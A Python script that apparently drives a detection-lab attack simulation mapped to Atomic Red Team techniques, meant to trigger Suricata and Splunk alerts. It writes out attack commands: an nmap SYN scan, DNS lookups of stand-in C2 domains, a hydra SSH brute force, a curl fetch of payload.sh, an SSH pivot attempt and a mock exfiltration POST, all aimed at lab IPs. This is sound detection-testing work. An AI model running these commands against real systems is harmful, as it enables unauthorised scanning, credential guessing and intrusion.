#!/usr/bin/env python3
"""
Detection Lab Attack Simulator
=============================================================================
Automated adversary emulation script implementing Atomic Red Team test
procedures to validate detection rules across the cyber kill chain.

Atomic Red Team Test Mappings:
- T1046: Network Service Discovery (Atomic Test #1 - Nmap Scan)
- T1090.003: C2 Multi-hop Proxy (Atomic Test - Tor2Web Gateway Resolution)
- T1105: Ingress Tool Transfer (Atomic Test #1 - Curl Payload Download)
- T1110.001: Password Guessing / Brute Force (Atomic Test #2 - Hydra SSH Brute Force)
- T1021.004: Remote Services: SSH (Atomic Test #1 - SSH Lateral Movement Pivot)
- T1048.003: Exfiltration Over Unencrypted Non-C2 Protocol (Atomic Test #1 - HTTP Upload Exfil)
=============================================================================
"""
import subprocess
import time
import sys

TARGET_IP = "192.168.64.128" # Default eth0 IP for Suricata monitoring
INTERNAL_PIVOT_IP = "192.168.64.130" # Simulated secondary internal host for lateral movement

def print_banner():
    print("===========================================")
    print("⚔️   Detection Lab Adversary Simulator    ⚔️")
    print("   Aligned with Atomic Red Team Tests      ")
    print("===========================================\n")

def run_nmap_scan():
    """Atomic Red Team T1046: Network Service Discovery"""
    print("[*] Simulating Network Service Discovery (Atomic T1046)...")
    try:
        subprocess.run(["nmap", "-sS", "-p", "1-1000", TARGET_IP], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("[+] Nmap SYN scan completed.")
    except FileNotFoundError:
        print("[-] Nmap not installed. Skipping.")

def run_dns_query():
    """Atomic Red Team T1090.003: Proxy / Tor2Web Gateway Resolution"""
    print("[*] Simulating C2 Communication (Atomic T1090.003)...")
    domains = ["malicious.xyz", "evil-c2.onion.ws", "bad-actor.tor2web.org"]
    for domain in domains:
        try:
            subprocess.run(["dig", domain], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            time.sleep(0.5)
        except FileNotFoundError:
            print("[-] Dig not installed. Skipping.")
    print("[+] Malicious DNS queries sent.")

def run_ssh_bruteforce():
    """Atomic Red Team T1110.001: SSH Password Guessing / Brute Force"""
    print("[*] Simulating SSH Brute Force (Atomic T1110.001)...")
    try:
        with open("/tmp/passwords.txt", "w") as f:
            f.write("password\n123456\nadmin\n")
        with open("/tmp/users.txt", "w") as f:
            f.write("root\nadmin\nfakeuser\n")

        subprocess.run(["hydra", "-L", "/tmp/users.txt", "-P", "/tmp/passwords.txt", f"ssh://{TARGET_IP}", "-t", "4"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=10)
        print("[+] SSH brute-force attempt completed.")
    except subprocess.TimeoutExpired:
        print("[+] SSH brute-force attempt completed (timed out).")
    except FileNotFoundError:
        print("[-] Hydra not installed. Skipping.")

def run_http_download():
    """Atomic Red Team T1105: Ingress Tool Transfer"""
    print("[*] Simulating Ingress Tool Transfer (Atomic T1105)...")
    try:
        subprocess.run(["curl", "-s", "--connect-timeout", "2", f"http://{TARGET_IP}/payload.sh"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("[+] Fake payload download attempted.")
    except FileNotFoundError:
        pass

def run_internal_ssh_lateral():
    """Atomic Red Team T1021.004: Remote Services: SSH Lateral Movement"""
    print("[*] Simulating Lateral Movement via SSH (Atomic T1021.004)...")
    try:
        # Simulate an internal SSH pivot attempt to secondary internal IP
        subprocess.run(["ssh", "-o", "ConnectTimeout=2", "-o", "BatchMode=yes", f"admin@{INTERNAL_PIVOT_IP}"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("[+] Internal SSH pivot simulation attempted.")
    except Exception:
        pass

def run_data_exfiltration():
    """Atomic Red Team T1048.003: Exfiltration Over Alternative Protocol (HTTP POST)"""
    print("[*] Simulating Data Exfiltration / Staging (Atomic T1048.003)...")
    try:
        # Send a mock data exfiltration POST request to simulated endpoint
        subprocess.run(["curl", "-s", "--connect-timeout", "2", "-X", "POST",
                        "-d", "exfil_test_payload_sensitive_data=12345",
                        f"http://{TARGET_IP}/upload/staging/exfil.bin"],
                       stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
        print("[+] Mock data exfiltration POST request sent.")
    except Exception:
        pass

def main():
    print_banner()
    print(f"Targeting: {TARGET_IP}\n")

    run_nmap_scan()
    time.sleep(1)

    run_dns_query()
    time.sleep(1)

    run_http_download()
    time.sleep(1)

    run_ssh_bruteforce()
    time.sleep(1)

    run_internal_ssh_lateral()
    time.sleep(1)

    run_data_exfiltration()

    print("\n[!] Attack simulation complete. Check Splunk for alerts across all tactics!")

if __name__ == "__main__":
    main()
